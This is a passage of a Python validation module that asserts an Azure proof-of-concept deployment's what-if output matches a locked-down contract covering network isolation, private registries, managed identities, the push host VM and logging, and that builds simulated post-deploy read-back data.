    (nic,) = by_type["Microsoft.Network/networkInterfaces"]
    ipcs = (nic.get("properties") or {}).get("ipConfigurations") or []
    for ipc in ipcs:
        assert not (ipc.get("properties") or {}).get("publicIPAddress"), (
            f"push host NIC carries a public IP: {ipc['properties']['publicIPAddress']}")
    assert len(ipcs) == 1, f"push host NIC IP configurations drifted: {ipcs}"
    got = (((ipcs[0].get("properties") or {}).get("subnet") or {}).get("id") or "").lower()
    assert got == subnet_ids[BUILD_SUBNET_NAME], f"push host NIC is not in {BUILD_SUBNET_NAME}: {got}"
    vp = vm.get("properties") or {}
    nics = [(n.get("id") or "").lower() for n in (vp.get("networkProfile") or {}).get("networkInterfaces") or []]
    assert nics == [nic["id"].lower()], f"push host NICs drifted: {nics}"
    os_profile = vp.get("osProfile") or {}
    linux = os_profile.get("linuxConfiguration") or {}
    assert linux.get("disablePasswordAuthentication") is True and not os_profile.get("adminPassword"), (
        f"push host allows password login: {linux.get('disablePasswordAuthentication')!r}")
    image = (vp.get("storageProfile") or {}).get("imageReference") or {}
    assert isinstance(image.get("version"), str) and PINNED_IMAGE_VERSION.fullmatch(image["version"]), (
        f"push host OS image is not pinned by version: {image.get('version')!r}")
    assert {k: image.get(k) for k in PUSH_HOST_IMAGE} == PUSH_HOST_IMAGE, (
        f"push host OS image drifted: {image}")
    assert (vp.get("hardwareProfile") or {}).get("vmSize") == PUSH_HOST_SIZE, f"push host size drifted: {vp.get('hardwareProfile')}"
    sec = vp.get("securityProfile") or {}
    assert {k: sec.get(k) for k in PUSH_HOST_SECURITY} == PUSH_HOST_SECURITY, f"push host security profile drifted: {sec}"
    ident = vm.get("identity") or {}
    attached = sorted(k.lower() for k in (ident.get("userAssignedIdentities") or {}))
    assert ident.get("type") == "UserAssigned" and attached == [push_id], f"push host identity drifted: {ident}"
    # The cloud-init (fix round 1, S-M1): what-if masks customData; a payload that shows it must
    # carry exactly the pinned bytes.
    custom_data = os_profile.get("customData")
    assert custom_data, "push host has no cloud-init customData"
    if custom_data != WHAT_IF_MASK:
        _check_cloud_init(custom_data)


def _check_what_if(result: dict, sub_id: str, gateway_static_ip: str = "") -> None:
    """What-if contract, valid both before the first deploy (all Create) and on an already
    deployed RG (NoChange / Modify, plus Ignore for resources not in the template).
    `gateway_static_ip`: the operator's second-pass value (empty on the first pass); the
    sandbox-to-gateway rules must target exactly its /32, else exactly the gateway subnet."""
    location, rg_name = _const("location"), _const("resourceGroupName")
    rg_id = f"/subscriptions/{sub_id}/resourceGroups/{rg_name}".lower()
    # The one change outside the PoC resource group (WI#16): the flow log, a child of the
    # subscription's existing Network Watcher. What-if lists that group's other resources as Ignore.
    nw_rg_id = f"/subscriptions/{sub_id}/resourceGroups/{_const('networkWatcherResourceGroupName')}".lower()
    flow_log_id = (f"{nw_rg_id}/providers/microsoft.network/networkwatchers/{_network_watcher_name()}"
                   f"/flowlogs/{FLOW_LOG_NAME}").lower()
    assert result["status"] == "Succeeded", result.get("error")
    changes = result["changes"]
    assert changes, "what-if reported no changes"

    by_type: dict[str, list[dict]] = {}
    change_types: dict[str, str] = {}
    unsupported: list[str] = []
    for c in changes:
        rid, ct = c["resourceId"], c["changeType"]
        assert ct != "Delete", f"{ct}: {rid} {_change_type(c)}"
        if ct == "Unsupported":
            symbol = _unsupported_gateway_dns(c, rg_id)
            assert symbol, (f"{ct}: {rid} {_change_type(c)} {c.get('unsupportedReason')}"
                            .replace(sub_id, "<subscription>"))
            unsupported.append(symbol)
            continue
        in_rg = rid.lower() == rg_id or rid.lower().startswith(rg_id + "/")
        if ct == "Ignore":
            # Exists in a targeted RG but is not in the template; what-if has no `after` for it.
            assert in_rg or rid.lower() == nw_rg_id or rid.lower().startswith(nw_rg_id + "/"), f"outside {rg_name}: {rid}"
            continue
        assert in_rg or rid.lower() == flow_log_id, f"outside {rg_name}: {rid}"
        assert ct in ("Create", "NoChange", "Modify", "Deploy"), f"unexpected changeType {ct}: {rid}"
        after = c.get("after")
        assert after, f"{ct} without an `after` payload: {rid}"
        if "location" in after:
            # Mirrors _check_placement: only the GLOBAL_LOCATION_TYPES are 'global'.
            want = "global" if after.get("type") in GLOBAL_LOCATION_TYPES else location
            assert after["location"] == want, f"resource placed outside {want}: {rid} location={after['location']}"
        # Mirrors _check_identities. A read-back may report an explicit `None` identity. The push
        # host VM alone carries one (exactly the push identity; _check_what_if_push_host).
        if after.get("type") != "Microsoft.Compute/virtualMachines":
            assert (after.get("identity") or {}).get("type", "None") == "None", (
                f"resource carries a managed identity block: {rid}: {after['identity']}")
        by_type.setdefault(after["type"], []).append(after)
        change_types[after["id"].lower()] = ct

    # The gateway DNS zone is Unsupported exactly when the gateway environment does not exist yet
    # (first deploy): then all three of its resources are, and nothing else is.
    envs = {e["name"]: e for e in by_type.get("Microsoft.App/managedEnvironments", [])}
    assert set(envs) == set(ENVIRONMENTS), f"environments drifted: {sorted(envs)}"
    first_deploy = change_types[envs[GATEWAY_ENV]["id"].lower()] == "Create"
    expected = dict(EXPECTED_WHAT_IF_RESOURCES)
    if unsupported or first_deploy:
        assert first_deploy, f"Unsupported gateway DNS changes on a deployed gateway environment: {unsupported}"
        assert sorted(unsupported) == sorted(GATEWAY_DNS_TYPES), f"gateway DNS what-if drifted: Unsupported {unsupported}"
        for rtype in GATEWAY_DNS_TYPES.values():
            expected[rtype] -= 1
        expected = {t: n for t, n in expected.items() if n}
    counts = {t: len(v) for t, v in by_type.items()}
    assert counts == expected, f"what-if inventory drifted: {counts}"

    # Resolved subnets, selected by name (a read-back need not keep the declaration order):
    # exactly the three pinned subnets, at main's default prefixes, each bound to its own NSG.
    (vnet,) = by_type["Microsoft.Network/virtualNetworks"]
    nsgs = {n["name"]: n for n in by_type["Microsoft.Network/networkSecurityGroups"]}
    assert set(nsgs) == set(EXPECTED_NSG_RULES), f"NSGs drifted: {sorted(nsgs)}"
    names = [s["name"] for s in vnet["properties"]["subnets"]]
    assert sorted(names) == sorted(EXPECTED_SUBNET_NAMES), f"subnets drifted: {names}"
    subnets = {s["name"]: s["properties"] for s in vnet["properties"]["subnets"]}
    prefixes = {name: EXPECTED_MAIN_PARAMS[param] for name, param in SUBNET_PREFIX_PARAMS.items()}
    for name, prefix in prefixes.items():
        assert subnets[name].get("addressPrefix") == prefix, f"subnet {name} prefix drifted: {subnets[name]}"
        if name in FIREWALL_SUBNETS:
            extra = sorted(k for k, v in subnets[name].items() if v and k != "addressPrefix")
            assert not extra, f"firewall subnet {name} drifted: sets {extra}"
            continue
        bound = (subnets[name].get("networkSecurityGroup") or {}).get("id", "")
        assert bound.lower() == nsgs[SUBNET_NSGS[name]]["id"].lower(), (
            f"subnet {name} is not bound to its NSG {SUBNET_NSGS[name]}: {subnets[name].get('networkSecurityGroup')}")
    for name in (ACA_SUBNET_NAME, SANDBOX_SUBNET_NAME):
        delegated = [d["properties"]["serviceName"] for d in subnets[name].get("delegations") or []]
        assert delegated == ["Microsoft.App/environments"], f"subnet {name} delegation drifted: {delegated}"
    assert not subnets[BUILD_SUBNET_NAME].get("delegations"), (
        f"push host subnet is delegated: {subnets[BUILD_SUBNET_NAME]['delegations']}")
    assert subnets[BUILD_SUBNET_NAME].get("defaultOutboundAccess") is False, (
        f"push host subnet has default outbound access: {subnets[BUILD_SUBNET_NAME].get('defaultOutboundAccess')!r}")
    assert subnets[PE_SUBNET_NAME].get("privateEndpointNetworkPolicies") == "Enabled", (
        f"private-endpoint subnet network policies drifted: {subnets[PE_SUBNET_NAME].get('privateEndpointNetworkPolicies')!r}")
    assert not subnets[PE_SUBNET_NAME].get("delegations"), (
        f"private-endpoint subnet is delegated: {subnets[PE_SUBNET_NAME]['delegations']}")
    subnet_ids = {name: f"{vnet['id']}/subnets/{name}".lower() for name in subnets}

    # Resolved endpoint IPs: the pinned values, inside the private-endpoint prefix.
    pe_net = ipaddress.ip_network(prefixes[PE_SUBNET_NAME])
    for name, ip in EXPECTED_ENDPOINT_IPS.items():
        assert ipaddress.ip_address(ip) in pe_net, f"registry endpoint IP {name}={ip} is outside {pe_net}"

    # The gateway destination: the second pass's static IP as a /32 (inside the gateway subnet),
    # else the gateway subnet itself.
    infra_net = ipaddress.ip_network(prefixes[ACA_SUBNET_NAME])
    if gateway_static_ip:
        assert ipaddress.ip_address(gateway_static_ip) in infra_net, (
            f"gateway static IP {gateway_static_ip} is outside the gateway subnet {infra_net}")
    gateway = f"{gateway_static_ip}/32" if gateway_static_ip else prefixes[ACA_SUBNET_NAME]

    # Resolved NSGs: the same contract, now with real values.
    subst = {"<infra>": prefixes[ACA_SUBNET_NAME], "<sandbox>": prefixes[SANDBOX_SUBNET_NAME], "<gateway>": gateway,
             "<build>": prefixes[BUILD_SUBNET_NAME],
             **{f"<{k}>": EXPECTED_ENDPOINT_IPS[v] for k, v in (
                 ("registry-ip", "registryEndpointIp"), ("data-ip", "registryDataEndpointIp"),
                 ("sandbox-registry-ip", "sandboxRegistryEndpointIp"),
                 ("sandbox-data-ip", "sandboxRegistryDataEndpointIp"))}}
    for name, nsg in nsgs.items():
        _check_nsg(name, nsg["properties"]["securityRules"], subst)

    # WI#16: route tables, firewall (resolved), against the same values.
    _check_what_if_routes(by_type, subnets, {**subst, "<firewall-ip>": EXPECTED_FIREWALL_PRIVATE_IP})
    _check_what_if_firewall(by_type, subnet_ids, prefixes)

    # Resolved environments: mirrors _check_environment.
    for name, env in envs.items():
        subnet, _, infra_rg_suffix = ENVIRONMENTS[name]
        ep = env["properties"]
        assert ep["vnetConfiguration"]["internal"] is True, f"environment is not internal: {name}"
        assert ep["peerAuthentication"]["mtls"]["enabled"] is True, f"mTLS between apps is off: {name}"
        assert ep.get("zoneRedundant") is False, f"environment zone redundancy drifted: {ep.get('zoneRedundant')!r}"
        profiles = [w.get("workloadProfileType") for w in ep.get("workloadProfiles") or []]
        assert profiles == ["Consumption"], f"workload profiles drifted: {profiles}"
        logs_cfg = ep.get("appLogsConfiguration") or {}
        assert logs_cfg.get("destination") == "azure-monitor" and not logs_cfg.get("logAnalyticsConfiguration"), (
            f"app logs configuration drifted: {logs_cfg}")
        # Mirrors the subnet wiring in _check_environment: the VNet's subnet of that name.
        got = (ep["vnetConfiguration"].get("infrastructureSubnetId") or "").lower()
        assert got == subnet_ids[subnet], f"environment subnet is not the pinned subnet: {name}: {got}"
        assert ep.get("infrastructureResourceGroup") == f"{rg_name}{infra_rg_suffix}", (
            f"environment infrastructure resource group drifted: {ep.get('infrastructureResourceGroup')}")

    # Resolved workspace: mirrors _check_workspace as far as what-if shows it. The live what-if
    # payload omits `features`, so it carries no disableLocalAuth (checked when present, e.g. in
    # a deployed read-back). Live evidence for it is post-deploy (WI#16/#17); until then it rests
    # on the tree check.
    laws = _check_what_if_workspaces(by_type)

    # Resolved diagnostic settings: mirrors _check_diagnostics (DIAG_TARGETS), nothing else.
    targets = {(t, n): a for t, n in DIAG_TARGETS for a in by_type.get(t, []) if a["name"] == n}
    covered = []
    for diag in by_type["Microsoft.Insights/diagnosticSettings"]:
        on = [k for k, a in targets.items()
              if diag["id"].lower().startswith(a["id"].lower() + "/providers/microsoft.insights/diagnosticsettings/")]
        assert len(on) == 1, f"diagnostic setting is not on a pinned resource: {diag['id']}"
        covered.append(on[0])
        workspace, categories, destination = DIAG_TARGETS[on[0]]
        dp = diag["properties"]
        assert (dp.get("workspaceId") or "").lower() == laws[workspace]["id"].lower(), (
            f"diagnostic setting of {on[0][1]} sends to {dp.get('workspaceId')}, not {workspace}")
        for key, value in dp.items():
            assert key in ("workspaceId", "logs", "logAnalyticsDestinationType") or not value, (
                f"diagnostic setting has an extra sink: {key}={value!r}")
        assert (dp.get("logAnalyticsDestinationType") or None) == destination, (
            f"diagnostic setting destination type drifted: {on[0][1]}: {dp.get('logAnalyticsDestinationType')!r}")
        _check_diag_logs(dp.get("logs", []), resolved=True, categories=categories)
    assert sorted(covered) == sorted(DIAG_TARGETS), f"diagnostic settings do not cover each pinned resource once: {covered}"

    # Resolved registries: mirror _check_registry (a read-back carries many more properties, so
    # the property set is not pinned here; every pinned property is), told apart by name.
    registries: dict[str, dict] = {}
    for acr in by_type["Microsoft.ContainerRegistry/registries"]:
        roles = [r for r, pfx in REGISTRY_NAME_PREFIXES.items() if acr["name"].startswith(pfx)]
        assert len(roles) == 1 and roles[0] not in registries, f"registry name drifted: {acr['name']}"
        registries[roles[0]] = acr
    for role, acr in registries.items():
        ap = acr["properties"]
        assert (acr.get("sku") or {}).get("name") == EXPECTED_REGISTRY_SKU["name"], (
            f"{role} registry SKU drifted: {acr.get('sku')}")
        assert ap.get("adminUserEnabled") is False, f"{role} registry admin user is enabled: {ap.get('adminUserEnabled')!r}"
        assert ap.get("publicNetworkAccess") == "Disabled", (
            f"{role} registry public network access is not disabled: {ap.get('publicNetworkAccess')!r}")
        assert ap.get("networkRuleBypassOptions") == "None", (
            f"{role} registry trusted-service bypass is not None: {ap.get('networkRuleBypassOptions')!r}")
        # A read-back carries more policies (quarantine, retention, ...); the export policy is compared.
        export = ((ap.get("policies") or {}).get("exportPolicy") or {}).get("status")
        assert export == "disabled", f"{role} registry export policy is not disabled: {export!r}"
        for key, value in REGISTRIES[role][2].items():
            if key != "policies":
                assert ap.get(key) == value, f"{role} registry properties drifted: {key}={ap.get(key)!r}"

    # Resolved private link: mirrors _check_private_link, one endpoint per registry.
    (zone,) = [z for z in by_type["Microsoft.Network/privateDnsZones"] if z["name"] == PRIVATE_DNS_ZONE] or [None]
    assert zone, f"private DNS zone drifted: {[z['name'] for z in by_type['Microsoft.Network/privateDnsZones']]}"
    endpoints: dict[str, dict] = {}
    for pe in by_type["Microsoft.Network/privateEndpoints"]:
        pp = pe["properties"]
        conns = pp.get("privateLinkServiceConnections") or []
        assert len(conns) == 1 and not pp.get("manualPrivateLinkServiceConnections"), (
            f"private endpoint connections drifted: {conns} {pp.get('manualPrivateLinkServiceConnections')}")
        target = conns[0]["properties"].get("privateLinkServiceId") or ""
        roles = [r for r, acr in registries.items() if target.lower() == acr["id"].lower()]
        assert roles, f"private endpoint does not target a PoC registry: {target}"
        assert roles[0] not in endpoints, f"{roles[0]} registry has more than one private endpoint: {pe['id']}"
        role = roles[0]
        endpoints[role] = pe
        assert conns[0]["properties"].get("groupIds") == ["registry"], (
            f"{role} private endpoint groupIds drifted: {conns[0]['properties'].get('groupIds')}")
        pe_subnet = (pp.get("subnet") or {}).get("id") or ""
        assert pe_subnet.lower() == subnet_ids[PE_SUBNET_NAME], (
            f"{role} private endpoint is not in the private-endpoint subnet: {pe_subnet}")
        # Exactly the two members, each on its pinned static IP (the NSGs allow exactly these).
        ip_var, data_ip_var = REGISTRIES[role][3]
        ip_configs = sorted((c["properties"].get("groupId"), c["properties"].get("memberName"),
                             c["properties"].get("privateIPAddress")) for c in pp.get("ipConfigurations") or [])
        assert ip_configs == [("registry", "registry", EXPECTED_ENDPOINT_IPS[ip_var]),
                              ("registry", f"registry_data_{location}", EXPECTED_ENDPOINT_IPS[data_ip_var])], (
            f"{role} private endpoint IP configurations drifted: {ip_configs}")
    assert set(endpoints) == set(REGISTRIES), f"private endpoints per registry drifted: {sorted(endpoints)}"
    links = by_type["Microsoft.Network/privateDnsZones/virtualNetworkLinks"]
    acr_links = [lk for lk in links if lk["id"].lower().startswith(zone["id"].lower() + "/virtualnetworklinks/")]
    assert len(acr_links) == 1, f"private DNS zone link is not on the privatelink zone: {[lk['id'] for lk in links]}"
    link_p = acr_links[0]["properties"]
    linked = (link_p.get("virtualNetwork") or {}).get("id") or ""
    assert linked.lower() == vnet["id"].lower(), f"private DNS zone is not linked to the PoC VNet: {linked}"
    assert link_p.get("registrationEnabled") is False, (
        f"private DNS zone link drifted: registrationEnabled={link_p.get('registrationEnabled')!r}")
    # The DNS policy's privatelink.azurecr.io exception holds only without internet fallback.
    assert link_p.get("resolutionPolicy", "Default") == "Default", (
        f"private DNS zone link falls back to internet resolution: {link_p.get('resolutionPolicy')!r}")
    groups = by_type["Microsoft.Network/privateEndpoints/privateDnsZoneGroups"]
    for role, pe in endpoints.items():
        mine = [g for g in groups if g["id"].lower().startswith(pe["id"].lower() + "/privatednszonegroups/")]
        assert len(mine) == 1, f"{role} private DNS zone group is not on its private endpoint: {[g['id'] for g in groups]}"
        zones = [(z.get("properties") or {}).get("privateDnsZoneId") or "" for z in
                 mine[0]["properties"].get("privateDnsZoneConfigs") or []]
        assert [z.lower() for z in zones] == [zone["id"].lower()], f"{role} private DNS zone group drifted: {zones}"

    # Resolved gateway DNS (once the gateway environment exists): mirrors _check_gateway_dns. The
    # zone is the gateway environment's default domain and the wildcard record its static IP,
    # inside the gateway subnet (compared exactly when the payload carries them).
    if not first_deploy:
        gw = envs[GATEWAY_ENV]["properties"]
        (gzone,) = [z for z in by_type["Microsoft.Network/privateDnsZones"] if z["name"] != PRIVATE_DNS_ZONE]
        if gw.get("defaultDomain"):
            assert gzone["name"] == gw["defaultDomain"], (
                f"gateway DNS zone is not the gateway environment's default domain: {gzone['name']}")
        (record,) = by_type["Microsoft.Network/privateDnsZones/A"]
        assert record["id"].lower() == gzone["id"].lower() + "/a/*", f"gateway DNS record is not the zone's wildcard: {record['id']}"
        ips = [a.get("ipv4Address") for a in (record.get("properties") or {}).get("aRecords") or []]
        assert len(ips) == 1 and ipaddress.ip_address(ips[0]) in infra_net, (
            f"gateway DNS record target drifted: {ips} (must be one address in {infra_net})")
        for want in (gw.get("staticIp"), gateway_static_ip):
            assert not want or ips == [want], f"gateway DNS record target drifted: {ips} != {want}"
        (glink,) = [lk for lk in links if lk not in acr_links]
        assert glink["id"].lower().startswith(gzone["id"].lower() + "/virtualnetworklinks/"), (
            f"gateway DNS link is not on the gateway zone: {glink['id']}")
        linked = ((glink["properties"].get("virtualNetwork")) or {}).get("id") or ""
        assert linked.lower() == vnet["id"].lower(), f"gateway DNS zone is not linked to the PoC VNet: {linked}"
        assert glink["properties"].get("registrationEnabled") is False, (
            f"gateway DNS link drifted: registrationEnabled={glink['properties'].get('registrationEnabled')!r}")
        # The DNS policy's gateway entry holds only without internet fallback (as for privatelink).
        assert glink["properties"].get("resolutionPolicy", "Default") == "Default", (
            f"gateway DNS link falls back to internet resolution: {glink['properties'].get('resolutionPolicy')!r}")

    # Resolved role assignments: AcrPull on the gateway registry, one per pull identity; AcrPush
    # (WI#27) on each registry, for the push identity alone.
    identities = {i["id"].lower(): i for i in by_type["Microsoft.ManagedIdentity/userAssignedIdentities"]}
    assert {i["name"] for i in identities.values()} == IDENTITY_NAMES, f"identities drifted: {sorted(i['name'] for i in identities.values())}"
    push_id = next(iid for iid, i in identities.items() if i["name"] == PUSH_IDENTITY_NAME)
    pulled, pushed = set(), []
    for ra in by_type["Microsoft.Authorization/roleAssignments"]:
        principal = ra["properties"]["principalId"]
        # Before the first deploy the principal is a reference to the identity; afterwards it
        # is that identity's resolved principal id.
        match = [iid for iid, i in identities.items()
                 if iid in principal.lower() or principal == i.get("properties", {}).get("principalId")]
        assert len(match) == 1, f"role assignment principal is not one of the PoC identities: {principal}"
        role = ra["properties"]["roleDefinitionId"].lower()
        if match[0] == push_id:
            assert role.endswith(f"/roleDefinitions/{ACR_PUSH_ROLE_ID}".lower()), f"push identity role is not AcrPush: {role}"
            scope = [r for r, acr in registries.items()
                     if ra["id"].lower().startswith(acr["id"].lower() + "/providers/microsoft.authorization/")]
            assert scope, f"AcrPush not scoped to a registry: {ra['id']}"
            pushed.append(scope[0])
            continue
        assert role.endswith(f"/roleDefinitions/{ACR_PULL_ROLE_ID}".lower()), (
            f"role is not AcrPull: {ra['properties']['roleDefinitionId']}")
        assert ra["id"].lower().startswith(registries["gateway"]["id"].lower() + "/providers/microsoft.authorization/"), (
            f"role assignment not scoped to the registry: {ra['id']}")
        pulled.add(match[0])
    assert pulled == set(identities) - {push_id}, "AcrPull does not cover exactly the two pull identities"
    assert sorted(pushed) == sorted(REGISTRIES), f"AcrPush is not on exactly the two registries: {pushed}"

    # WI#27: the push host.
    _check_what_if_push_host(by_type, subnet_ids, push_id)

    # WI#16: the DNS resolver policy, the flow log and its storage, the probe job.
    _check_what_if_dns(by_type, vnet, registries, envs[GATEWAY_ENV], first_deploy)
    _check_what_if_flow_log(by_type, flow_log_id, subnet_ids)
    _check_what_if_probe_job(by_type, envs)
    # WI#27 / R-IMAGE-ALLOWLIST: every container image reference in the resolved payloads.
    allowlist = image_allowlist.parse_image_allowlist(IMAGE_ALLOWLIST_FILE.read_text())
    # Fix round 3: Microsoft.App payloads get the same case-insensitive rules (ASCII keys, unique
    # after case-folding; every `image` value a listed digest; image-shaped literals under any key)
    # and no expression at all, since a what-if payload is resolved (an unresolved reference() fails).
    for after in (a for afters in by_type.values() for a in afters):
        if str(after.get("type", "")).casefold().startswith("microsoft.app/"):
            refs = _aca_image_refs(after)
        else:
            refs = list(_image_ref_values(after))
        for ref in refs:
            _check_image_ref(ref, allowlist)


# SIMULATED read-back values for the gateway environment (nothing is deployed yet).
SIM_GATEWAY_DOMAIN = "synthetic-gateway-0000.swedencentral.azurecontainerapps.io"
SIM_GATEWAY_STATIC_IP = "10.40.0.200"


def _gateway_dns_afters(rg_id: str, vnet_id: str, domain: str, static_ip: str) -> list[dict]:
    """The gateway DNS module's resources as what-if resolves them once the gateway environment exists."""
    zone_id = f"{rg_id}/providers/Microsoft.Network/privateDnsZones/{domain}"
    return [
        {"apiVersion": "synthetic", "id": zone_id, "name": domain, "type": GATEWAY_DNS_TYPES["zone"], "location": "global"},
        {"apiVersion": "synthetic", "id": zone_id + "/A/*", "name": "*", "type": GATEWAY_DNS_TYPES["wildcard"],
         "properties": {"ttl": 3600, "aRecords": [{"ipv4Address": static_ip}]}},
        {"apiVersion": "synthetic", "id": zone_id + "/virtualNetworkLinks/vnet-link", "name": "vnet-link",
         "type": GATEWAY_DNS_TYPES["vnetLink"], "location": "global",
         "properties": {"registrationEnabled": False, "virtualNetwork": {"id": vnet_id}}},
    ]


def _as_deployed(result: dict, change_type: str = "NoChange", static_ip: str = SIM_GATEWAY_STATIC_IP) -> dict:
    """The same what-if as an already-deployed RG would report it (SIMULATED: no deployment
    exists yet): every entry relabelled `change_type` with resolved principal ids, the gateway
    environment's default domain and static IP read back, the gateway DNS resources resolved in
    place of their first-deploy Unsupported entries, plus an Ignore entry (no `after`) for a
    resource the template does not manage."""
    deployed = copy.deepcopy(result)
    had_unsupported = any(c["changeType"] == "Unsupported" for c in deployed["changes"])
    # Ignore entries (resources in a targeted resource group that the template does not manage,
    # such as NetworkWatcherRG's Network Watchers) stay as they are.
    ignored = [c for c in deployed["changes"] if c["changeType"] == "Ignore"]
    deployed["changes"] = [c for c in deployed["changes"] if c["changeType"] not in ("Unsupported", "Ignore")]
    principals = {}
    for c in deployed["changes"]:
        c["changeType"], c["before"] = change_type, copy.deepcopy(c["after"])
        if c["after"]["type"] == "Microsoft.ManagedIdentity/userAssignedIdentities":
            pid = "00000000-0000-0000-0000-%012d" % (len(principals) + 1)
            c["after"].setdefault("properties", {})["principalId"] = pid
            principals[c["after"]["id"].lower()] = pid
    for c in deployed["changes"]:
        if c["after"]["type"] == "Microsoft.Authorization/roleAssignments":
            ref = c["after"]["properties"]["principalId"].lower()
            (pid,) = [p for iid, p in principals.items() if iid in ref]
            c["after"]["properties"]["principalId"] = pid
        if c["after"]["type"] == "Microsoft.App/managedEnvironments":
            # Read-back shape of a deployed environment: its default domain and static IP.
            gateway = c["after"]["name"] == GATEWAY_ENV
            c["after"]["properties"].update(
                defaultDomain=SIM_GATEWAY_DOMAIN if gateway else "synthetic-sandbox-0000.swedencentral.azurecontainerapps.io",
                staticIp=static_ip if gateway else "10.40.2.60")
        if c["after"]["type"] == "Microsoft.Network/privateEndpoints":
            # Read-back shape of a deployed private endpoint: connection state, NIC, DNS configs.
            pp = c["after"]["properties"]
            first_ip = pp["ipConfigurations"][0]["properties"]["privateIPAddress"]
            pp.update(manualPrivateLinkServiceConnections=[], provisioningState="Succeeded",
                      networkInterfaces=[{"id": c["after"]["id"] + ".nic"}],
                      customDnsConfigs=[{"fqdn": "registry.privatelink.azurecr.io", "ipAddresses": [first_ip]}])
            pp["privateLinkServiceConnections"][0]["properties"]["privateLinkServiceConnectionState"] = {
                "status": "Approved", "description": "Auto-Approved"}
        if c["after"]["type"] == "Microsoft.ContainerRegistry/registries":
            # Read-back shape of a deployed registry: many more properties than the template sets.
            c["after"]["properties"].update(loginServer=c["after"]["name"] + ".azurecr.io", provisioningState="Succeeded")
            c["after"]["properties"].setdefault("anonymousPullEnabled", False)
            c["after"]["properties"]["policies"].update(
                quarantinePolicy={"status": "disabled"}, retentionPolicy={"days": 7, "status": "disabled"},
                trustPolicy={"type": "Notary", "status": "disabled"})
        if c["after"]["type"] == "Microsoft.OperationalInsights/workspaces":
            # Read-back shape of a deployed workspace SKU (extra fields besides the name).
            c["after"]["properties"]["sku"]["lastSkuUpdate"] = "2026-01-01T00:00:00Z"
        if c["after"]["type"] == "Microsoft.Network/azureFirewalls":
            # Read-back: the private IPs Azure handed out, and provisioning state.
            fp = c["after"]["properties"]
            fp["ipConfigurations"][0]["properties"]["privateIPAddress"] = EXPECTED_FIREWALL_PRIVATE_IP
            fp["managementIpConfiguration"]["properties"]["privateIPAddress"] = "10.40.3.68"
            fp.update(provisioningState="Succeeded", hubIPAddresses={"privateIPAddress": EXPECTED_FIREWALL_PRIVATE_IP})
        if c["after"]["type"] == "Microsoft.Network/firewallPolicies":
            c["after"]["properties"].update(firewalls=[{"id": "x"}], ruleCollectionGroups=[{"id": "y"}], childPolicies=[])
        if c["after"]["type"] == "Microsoft.Network/firewallPolicies/ruleCollectionGroups":
            # Read-back: every optional rule field present but empty.
            c["after"]["properties"]["provisioningState"] = "Succeeded"
            for coll in c["after"]["properties"]["ruleCollections"]:
                for rule in coll["rules"]:
                    rule.update(terminateTLS=False, fqdnTags=[], webCategories=[], targetUrls=[], sourceIpGroups=[],
                                destinationAddresses=[], httpHeadersToInsert=[], description=None)
        if c["after"]["type"] == "Microsoft.Network/routeTables":
            c["after"]["properties"].update(provisioningState="Succeeded", subnets=[{"id": "z"}])
            for route in c["after"]["properties"]["routes"]:
                route["properties"].update(provisioningState="Succeeded", hasBgpOverride=False)
        if c["after"]["type"] == "Microsoft.Network/dnsResolverDomainLists" and c["after"]["name"] == "dnsdl-fap-gateway":
            # Resolved once the gateway environment exists.
            c["after"]["properties"]["domains"] = [f"{SIM_GATEWAY_DOMAIN}."]
        if c["after"]["type"] == "Microsoft.Storage/storageAccounts":
            c["after"]["properties"].update(provisioningState="Succeeded", encryption={"keySource": "Microsoft.Storage"},
                                            primaryEndpoints={"blob": "https://x.blob.core.windows.net/"})
            c["after"]["properties"]["networkAcls"].update(ipRules=[], virtualNetworkRules=[])
        if c["after"]["type"] == "Microsoft.App/jobs":
            c["after"]["properties"].update(provisioningState="Succeeded", eventStreamEndpoint="https://x")
        if c["after"]["type"] == "Microsoft.Insights/diagnosticSettings":
            # Read-back shape of a deployed diagnostic setting: empty sinks, retention policy.
            c["after"]["properties"].update(
                storageAccountId=None, eventHubAuthorizationRuleId=None, eventHubName=None,
                marketplacePartnerId=None, serviceBusRuleId=None, metrics=[])
            for log in c["after"]["properties"]["logs"]:
                log.update(categoryGroup=None, retentionPolicy={"days": 0, "enabled": False})
    rg = next(c for c in deployed["changes"] if c["after"]["type"] == "Microsoft.Resources/resourceGroups")
    if had_unsupported:
        vnet = next(c for c in deployed["changes"] if c["after"]["type"] == "Microsoft.Network/virtualNetworks")
        for after in _gateway_dns_afters(rg["resourceId"], vnet["after"]["id"], SIM_GATEWAY_DOMAIN, static_ip):
            deployed["changes"].append({"changeType": change_type, "resourceId": after["id"],
                                        "before": copy.deepcopy(after), "after": after})
    deployed["changes"].append({"changeType": "Ignore", "resourceId": rg["resourceId"] +
                                "/providers/Microsoft.Insights/actionGroups/unmanaged",
                                "after": None, "before": None})
    deployed["changes"].extend(ignored)
    return deployed


_FAKE_SUB = "00000000-0000-0000-0000-000000000000"


def _unsupported_dns_change(rg_id: str, symbol: str, env: str = GATEWAY_ENV, rtype: str | None = None) -> dict:
    """A first-deploy Unsupported entry for one gateway DNS resource, shaped like the live answer:
    its resource id is an unevaluated resourceId() over the environment's default domain.
    `rtype` overrides the type in that id (default: the symbol's)."""
    sub, rg = re.fullmatch(r"/subscriptions/([^/]+)/resourceGroups/([^/]+)", rg_id).groups()
    domain = f"reference('{rg_id}/providers/Microsoft.App/managedEnvironments/{env}', '2024-03-01').defaultDomain"
    child = ("filter(split(format('{{0}}/{{1}}', {d}, '{n}'), '/'), lambda('x', not(empty(lambdaVariables('x')))))[1]")
    names = {"zone": domain, "wildcard": f"{domain}, " + child.format(d=domain, n="*"),
             "vnetLink": f"{domain}, " + child.format(d=domain, n="vnet-link")}[symbol]
    rid = f"[resourceId('{sub}', '{rg}', '{rtype or GATEWAY_DNS_TYPES[symbol]}', {names})]"
    return {"changeType": "Unsupported", "resourceId": rid, "before": None, "after": None, "unsupportedReason": (
        f"Changes to the resource declared at 'properties.template.resources.gatewayDns.properties.template."
        f"resources.{symbol}' on line 1 and column 1 cannot be analyzed because its resource ID or API version "
        f"cannot be calculated until the deployment is under way. Please see "
        f"https://aka.ms/WhatIfUnidentifiableResource for more guidance.")}


def _synthetic_what_if(gateway_static_ip: str = "") -> dict:
    """A first-deploy what-if result shaped like the live FullResourcePayloads answer (gateway DNS
    resources Unsupported). `gateway_static_ip`: as if the second pass's parameter were passed."""
    loc, rg = _const("location"), _const("resourceGroupName")
    rg_id = f"/subscriptions/{_FAKE_SUB}/resourceGroups/{rg}"
    prov = rg_id + "/providers/"
